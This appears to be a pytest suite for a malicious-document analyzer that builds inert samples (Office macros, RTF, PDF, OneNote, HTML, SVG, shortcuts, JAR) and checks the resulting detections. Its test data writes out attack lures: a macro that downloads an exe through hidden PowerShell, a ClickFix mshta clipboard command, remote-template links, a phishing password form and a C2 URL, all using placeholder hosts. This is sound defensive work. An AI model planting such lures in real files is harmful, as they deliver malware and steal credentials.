"""Documents and small files that open instead of run (doc_inspect.py). Every file here is made by the test and does
nothing: the "payloads" are a few bytes that only look like a program or a script."""
import base64
import io
import struct
import zipfile
import zlib

import pytest

import analyzer
import doc_inspect as di
import pipeline

UNSIGNED = {"status": "NotSigned", "message": "", "signer": "", "issuer": ""}
FAKE_EXE = b"MZ" + b"\x00" * 200


def cats(findings, *levels):
    return {f["category"] for f in findings if not levels or f["severity"] in levels}


# ---------------------------------------------------------------- builders
def make_ole(streams, small=()):
    """A minimal compound file. Streams named in `small` go through the mini stream, like real small ones do."""
    sec = 512
    body, fat, entries = [], [], []

    def store(data):
        first = len(body)
        parts = [data[i:i + sec].ljust(sec, b"\x00") for i in range(0, len(data), sec)] or [bytes(sec)]
        for i, p in enumerate(parts):
            body.append(p)
            fat.append(first + i + 1 if i + 1 < len(parts) else 0xFFFFFFFE)
        return first

    mini, mini_fat = b"", []
    for name, data in streams.items():
        if name in small:
            first = len(mini) // 64
            n = (len(data) + 63) // 64
            mini_fat += [first + i + 1 if i + 1 < n else 0xFFFFFFFE for i in range(n)]
            mini += data.ljust(n * 64, b"\x00")
            entries.append((name, 2, first, len(data)))
        else:
            data = data.ljust(4096, b"\x00")
            entries.append((name, 2, store(data), len(data)))
    mini_start = store(mini) if mini else 0xFFFFFFFE
    mini_fat_start = store(struct.pack(f"<{len(mini_fat)}I", *mini_fat).ljust(sec, b"\xff")) if mini else 0xFFFFFFFE
    raw = b""
    for name, kind, start, size in [("Root Entry", 5, mini_start, len(mini))] + entries:
        n = name.encode("utf-16le") + b"\x00\x00"
        raw += (n.ljust(64, b"\x00") + struct.pack("<HBB", len(n), kind, 1) + b"\xff" * 12).ljust(116, b"\x00") + struct.pack("<IQ", start, size)
    dir_start = store(raw)
    fat_sector = len(body)
    fat.append(0xFFFFFFFD)
    body.append(struct.pack(f"<{len(fat)}I", *fat).ljust(sec, b"\xff"))
    head = (di.OLE_MAGIC + bytes(16) + struct.pack("<HHHHH", 0x3E, 3, 0xFFFE, 9, 6) + bytes(6)
            + struct.pack("<IIIIIIIII", 0, 1, dir_start, 0, 4096, mini_fat_start, 1 if mini else 0, 0xFFFFFFFE, 0)
            + struct.pack("<I", fat_sector)).ljust(sec, b"\xff")
    return head + b"".join(body)


def vba_stream(source):
    """Compiled part (junk) + the source packed the way Office does, using literals only."""
    out = b"\x01"
    data = source.encode("cp1252")
    for i in range(0, len(data), 3000):
        chunk = data[i:i + 3000]
        packed = b"".join(b"\x00" + chunk[j:j + 8] for j in range(0, len(chunk), 8))
        out += struct.pack("<H", 0xB000 | (len(packed) - 1)) + packed
    return b"\x16\x01\x02compiled" + out


MACRO = ('Attribute VB_Name = "ThisDocument"\r\nSub Document_Open()\r\n'
         ' x = "powershell -WindowStyle Hidden Invoke-WebRequest https://drop.example/a.exe"\r\n CreateObject("WScript.Shell").Run x, 0\r\nEnd Sub\r\n')


def ooxml(parts):
    b = io.BytesIO()
    with zipfile.ZipFile(b, "w", zipfile.ZIP_DEFLATED) as zf:
        zf.writestr("[Content_Types].xml", "<Types/>")
        for k, v in parts.items():
            zf.writestr(k, v)
    return b.getvalue()


# ---------------------------------------------------------------- macros
def test_vba_decompression_matches_the_example_of_the_specification():
    packed = bytes.fromhex("012fb000236161616263646582660070616768696a013808616b6c00306d6e6f70067102700410727374757610777879 7a003c".replace(" ", ""))
    assert di.vba_decompress(packed) == b"#aaabcdefaaaaghijaaaaaklaaamnopqaaaaaaaaaaaarstuvwxyzaaa"


@pytest.mark.parametrize("small", [(), ("ThisDocument",)])
def test_macro_source_is_read_from_old_and_new_office_files(tmp_path, small):
    ole = make_ole({"dir": b"x", "ThisDocument": vba_stream(MACRO)}, small)
    assert "drop.example" in di.vba_source(di.Ole(ole))
    for name, data in (("a.doc", ole), ("a.dotm", ooxml({"word/vbaProject.bin": ole})), ("a.xlsb", ooxml({"xl/vbaProject.bin": ole}))):
        f = tmp_path / name
        f.write_bytes(data)
        res = analyzer.analyze_single_file(str(f), UNSIGNED)
        assert any("Makro" in c for c in cats(res["format_findings"], "high")), name
        assert any("Gizli Komut" in s["category"] for s in res["string_findings"]), name     # rules see the unpacked source
        assert "https://drop.example/a.exe" in res["interesting_urls"], name


def test_a_harmless_macro_is_not_red():
    src = 'Attribute VB_Name = "Module1"\r\nSub Topla()\r\n Range("A1").Value = 5\r\nEnd Sub\r\n'
    findings, _ = di.inspect("a.xls", ".xls", make_ole({"Module1": vba_stream(src)}))
    assert findings and not cats(findings, "high", "critical")


def test_excel4_macro_sheets():
    def rec(kind, body):
        return struct.pack("<HH", kind, len(body)) + body
    sheet = rec(0x85, struct.pack("<I", 0) + b"\x01\x01" + b"\x05\x00Macro")
    name = rec(0x18, struct.pack("<HBBHHH", 0x20, 0, 1, 0, 0, 0) + b"\x00" * 4 + b"\x00\x01")
    findings, _ = di.inspect("a.xls", ".xls", make_ole({"Workbook": rec(0x809, bytes(16)) + sheet + name}))
    assert cats(findings, "high") == {"Excel 4.0 Makrosu"} and "gizlenmiş" in findings[0]["description"]
    normal = rec(0x85, struct.pack("<I", 0) + b"\x00\x00" + b"\x05\x00Sayfa")
    assert di.inspect("a.xls", ".xls", make_ole({"Workbook": rec(0x809, bytes(16)) + normal}))[0] == []
    findings, _ = di.inspect("a.xlsm", ".xlsm", ooxml({"xl/macrosheets/sheet1.xml": "<x/>", "xl/workbook.xml": '<sheet name="a" state="veryHidden"/>'}))
    assert cats(findings, "high") == {"Excel 4.0 Makrosu"}


# ---------------------------------------------------------------- things a document loads or carries
def test_remote_template_is_red_and_an_ordinary_link_is_not():
    rel = '<Relationship Id="r1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/{}" Target="{}" TargetMode="External"/>'
    bad, _ = di.inspect("a.docx", ".docx", ooxml({"word/document.xml": "<w/>", "word/_rels/settings.xml.rels": rel.format("attachedTemplate", "https://evil.example/t.dotm")}))
    assert cats(bad, "high") == {"Office Harici Şablon / Bağlantı"}
    ok, _ = di.inspect("a.docx", ".docx", ooxml({"word/document.xml": "<w/>", "word/_rels/document.xml.rels": rel.format("hyperlink", "https://example.org/")}))
    assert ok == []


def test_dde_field_split_over_runs():
    doc = "<w:t>DDEAUTO </w:t><w:t>c:\\\\windows\\\\system32\\\\cmd.exe</w:t>"
    assert cats(di.inspect("a.docx", ".docx", ooxml({"word/document.xml": doc}))[0], "high") == {"Belge İçi Komut (DDE)"}


def test_embedded_program_in_an_ole_object():
    native = b"\x02\x00" + b"fatura.pdf.exe\x00" + b"C:\\a.exe\x00" + bytes(4) + struct.pack("<I", 4) + b"a\x00\x00\x00" + struct.pack("<I", len(FAKE_EXE)) + FAKE_EXE
    obj = make_ole({"\x01Ole10Native": struct.pack("<I", len(native)) + native})
    findings, _ = di.inspect("a.docx", ".docx", ooxml({"word/document.xml": "", "word/embeddings/oleObject1.bin": obj}))
    assert cats(findings, "critical") == {"Office Gömülü Çalıştırılabilir"} and "fatura.pdf.exe" in findings[0]["description"]


def test_password_protected_document_is_named():
    assert cats(di.inspect("a.docx", ".docx", make_ole({"EncryptedPackage": b"x"}))[0]) == {"Şifreli Belge"}


def test_rtf_tricks():
    def rtf(body):
        return di.inspect("a.doc", ".doc", b"{\\rtf1 " + body + b"}")[0]
    equation = (b"\x01\x05\x00\x00\x02\x00\x00\x00\x0b\x00\x00\x00Equation.3\x00").hex().encode()
    assert cats(rtf(b"{\\object\\objemb{\\*\\objdata " + b" ".join(equation[i:i + 7] for i in range(0, len(equation), 7)) + b"}}"), "high") == {"Denklem Düzenleyici Nesnesi"}
    assert cats(rtf(b"{\\*\\template http://evil.example/t.dotm}"), "high") == {"Office Harici Şablon / Bağlantı"}
    assert cats(rtf(b"{\\object\\objautlink\\objupdate{\\*\\objdata " + b"OLE2Link".hex().encode() + b"}}"), "high") == {"Office Harici Şablon / Bağlantı"}
    assert rtf(b"{\\*\\template C:\\\\Normal.dotm} Merhaba") == []


def test_onenote_attachment():
    def one(payload):
        return di.ONENOTE_MAGIC + bytes(100) + di._ONENOTE_FILE + struct.pack("<Q", len(payload)) + bytes(12) + payload + bytes(16)
    findings, text = di.inspect("a.one", ".one", one(b"<html><script>new ActiveXObject('WScript.Shell')</script></html>"))
    assert cats(findings, "critical") == {"Belgeye Gömülü Çalıştırılabilir"} and "WScript" in text
    assert di.inspect("a.one", ".one", one(b"\x89PNG\r\n\x1a\n" + bytes(50)))[0] == []


# ---------------------------------------------------------------- PDF
def test_pdf_objects_hidden_in_a_packed_stream_and_in_escaped_names():
    inner = zlib.compress(b"5 0 << /S /JavaScript /JS (this.exportDataObject({cName:'a.exe',nLaunch:2})) >>")
    pdf = (b"%PDF-1.7\n1 0 obj << /OpenAction 5 0 R >> endobj\n2 0 obj << /Type /ObjStm /Filter /FlateDecode /Length "
           + str(len(inner)).encode() + b" >>\nstream\n" + inner + b"\nendstream\nendobj")
    findings, text = di.inspect("a.pdf", ".pdf", pdf)
    assert cats(findings, "high") == {"Şüpheli PDF Eylemi", "PDF İçinde Şüpheli Betik"} and "exportDataObject" in text
    assert cats(di.inspect("a.pdf", ".pdf", b"%PDF-1.7\n1 0 obj << /#4Caunch << /F (cmd.exe) >> >>")[0], "high") == {"Şüpheli PDF Eylemi"}


def test_pdf_links_are_listed_and_do_not_alarm(tmp_path):
    f = tmp_path / "fatura.pdf"
    f.write_bytes(b"%PDF-1.7\n1 0 obj << /A << /S /URI /URI (https://portal.example/fatura?id=5) >> >>")
    res = analyzer.analyze_single_file(str(f), UNSIGNED)
    assert res["format_findings"] == [] and "https://portal.example/fatura?id=5" in res["interesting_urls"]


# ---------------------------------------------------------------- web pages
def test_file_hidden_in_a_web_page():
    blob = base64.b64encode(b"PK\x03\x04" + bytes(range(256)) * 4).decode()
    page = f"<html><script>var d=atob('{blob}');var b=new Blob([d]);var a=document.createElement('a');a.href=URL.createObjectURL(b);a.download='fatura.zip';a.click()</script>"
    assert cats(di.inspect("a.html", ".html", page.encode())[0], "critical") == {"HTML İçinde Saklı Dosya"}
    picture = base64.b64encode(b"\x89PNG\r\n\x1a\n" + bytes(1000)).decode()
    assert di.inspect("a.html", ".html", f"<html><img src=\"data:image/png;base64,{picture}\">".encode())[0] == []


def test_paste_and_run_page():
    page = b"<html><p>Press Win + R, then Ctrl + V and press Enter</p><script>navigator.clipboard.writeText('mshta https://evil.example/v')</script>"
    assert "Kopyala-Yapıştır Tuzağı (ClickFix)" in cats(di.inspect("a.html", ".html", page)[0], "critical")
    docs = b"<html><pre>curl https://example.org</pre><button onclick=\"navigator.clipboard.writeText('curl -O x')\">Copy</button>"
    assert di.inspect("a.html", ".html", docs)[0] == []


def test_svg_with_script_and_plain_svg():
    bad = b"<?xml version='1.0'?><svg xmlns='http://www.w3.org/2000/svg'><script>window.location='https://evil.example'</script></svg>"
    assert cats(di.inspect("fatura.svg", ".svg", bad)[0], "high") == {"Resim Dosyasında Betik (SVG)"}
    assert di.inspect("logo.svg", ".svg", b"<svg xmlns='http://www.w3.org/2000/svg'><path d='M0 0'/></svg>")[0] == []


def test_local_page_asking_for_a_password():
    page = b"<html><form action='https://evil.example/p.php'><input type='email'><input type='password'></form>"
    assert cats(di.inspect("a.htm", ".htm", page)[0], "high") == {"Parola İsteyen Yerel Sayfa"}
    assert di.inspect("a.htm", ".htm", b"<html><form action='/login'><input type='password'></form>")[0] == []


# ---------------------------------------------------------------- shortcuts, scripts, Java
@pytest.mark.parametrize("name,text,bad", [
    ("a.url", "[InternetShortcut]\nURL=file://203.0.113.9@80/share/setup.exe\n", True),
    ("a.url", "[InternetShortcut]\nURL=https://example.org/\nIconFile=\\\\203.0.113.9\\x\\a.ico\n", True),
    ("a.url", "[InternetShortcut]\nURL=https://example.org/\nIconFile=C:\\a.ico\n", False),
    ("a.library-ms", '<libraryDescription xmlns="http://schemas.microsoft.com/windows/2009/library"><url>\\\\203.0.113.9@80\\share</url></libraryDescription>', True),
    ("a.library-ms", '<libraryDescription xmlns="http://schemas.microsoft.com/windows/2009/library"><url>knownfolder:{FDD39AD0}</url></libraryDescription>', False),
    ("a.rdp", "full address:s:203.0.113.9\ndrivestoredirect:s:*\n", True),
    ("a.iqy", "WEB\n1\nhttps://evil.example/x\n", True),
])
def test_small_files_that_point_elsewhere(name, text, bad):
    findings, _ = di.inspect(name, "." + name.split(".", 1)[1], text.encode())
    assert bool(findings) is bad


def test_encoded_script():
    assert cats(di.inspect("a.vbe", ".vbe", b"#@~^XAAAAA==abc")[0], "high") == {"Kodlanmış Betik"}


def test_jar_texts_are_read(tmp_path):
    b = io.BytesIO()
    with zipfile.ZipFile(b, "w", zipfile.ZIP_DEFLATED) as zf:
        zf.writestr("META-INF/MANIFEST.MF", "Main-Class: a\n")
        zf.writestr("a.class", b"\xca\xfe\xba\xbe java/lang/Runtime\x00java/util/Base64\x00java/net/URL\x00https://c2.example/gate")
    f = tmp_path / "a.jar"
    f.write_bytes(b.getvalue())
    res = analyzer.analyze_single_file(str(f), UNSIGNED)
    assert cats(res["format_findings"]) == {"Şüpheli Java Arşivi"} and "https://c2.example/gate" in res["interesting_urls"]


def test_shortcut_command_pushed_out_of_sight(tmp_path):
    def lnk(args):
        strings = b"".join(struct.pack("<H", len(x)) + x.encode("utf-16le") for x in (args,))
        env = struct.pack("<II", 0x314, 0xA0000001) + b"%ComSpec%".ljust(260, b"\x00") + "%ComSpec%\\powershell.exe".encode("utf-16le").ljust(520, b"\x00")
        return struct.pack("<I", 0x4C) + analyzer._LNK_CLSID + struct.pack("<I", 0x20 | 0x80 | 0x200) + bytes(52) + strings + env + bytes(4)
    f = tmp_path / "Belge.lnk"
    f.write_bytes(lnk(" " * 300 + "-c calc"))
    res = analyzer.analyze_single_file(str(f), UNSIGNED)
    assert res["lnk_info"]["env_target"] == "%ComSpec%\\powershell.exe"
    assert {"Gizlenmiş Kısayol Komutu", "LNK Kısayol Komutu"} <= cats(res["format_findings"], "high")
    f.write_bytes(lnk("--profile-directory=Default"))
    assert "Gizlenmiş Kısayol Komutu" not in cats(analyzer.analyze_single_file(str(f), UNSIGNED)["format_findings"])


# ---------------------------------------------------------------- robustness and selection
def test_damaged_documents_never_raise():
    import random
    rng = random.Random(5)
    base = [make_ole({"ThisDocument": vba_stream(MACRO), "Workbook": bytes(300)}, ("ThisDocument",)), ooxml({"word/document.xml": "x" * 500}),
            b"{\\rtf1 {\\objdata 0102" + b"41" * 300 + b"}}", di.ONENOTE_MAGIC + di._ONENOTE_FILE * 4 + b"\xff" * 40,
            b"%PDF-1.7 /FlateDecode /ObjStm stream\n" + zlib.compress(b"x" * 1000) + b" #zz", b"<svg><script>" + b"A" * 500]
    exts = [".doc", ".docx", ".rtf", ".one", ".pdf", ".svg"]
    for _ in range(300):
        i = rng.randrange(len(base))
        d = bytearray(base[i])
        for _ in range(rng.randrange(1, 12)):
            d[rng.randrange(len(d))] = rng.randrange(256)
        di.inspect("a" + exts[i], exts[i], bytes(d[:rng.randrange(1, len(d))]))


def test_documents_are_analyzed_but_never_uploaded(tmp_path, run_job):
    f = tmp_path / "belge.docx"
    f.write_bytes(ooxml({"word/document.xml": "<w/>", "word/_rels/settings.xml.rels":
                         '<Relationship Type="x/attachedTemplate" Target="https://evil.example/t.dotm" TargetMode="External"/>'}))
    job = run_job(f)
    assert job.state["static"] and job.state["verdict"]["level"] == "red"
    assert "T1221" in {t["id"] for t in job.state["verdict"]["attack"]}
    inv = pipeline._load_inventory(job)
    assert not any(pipeline._uploadable(r, inv) for r in inv["files"])
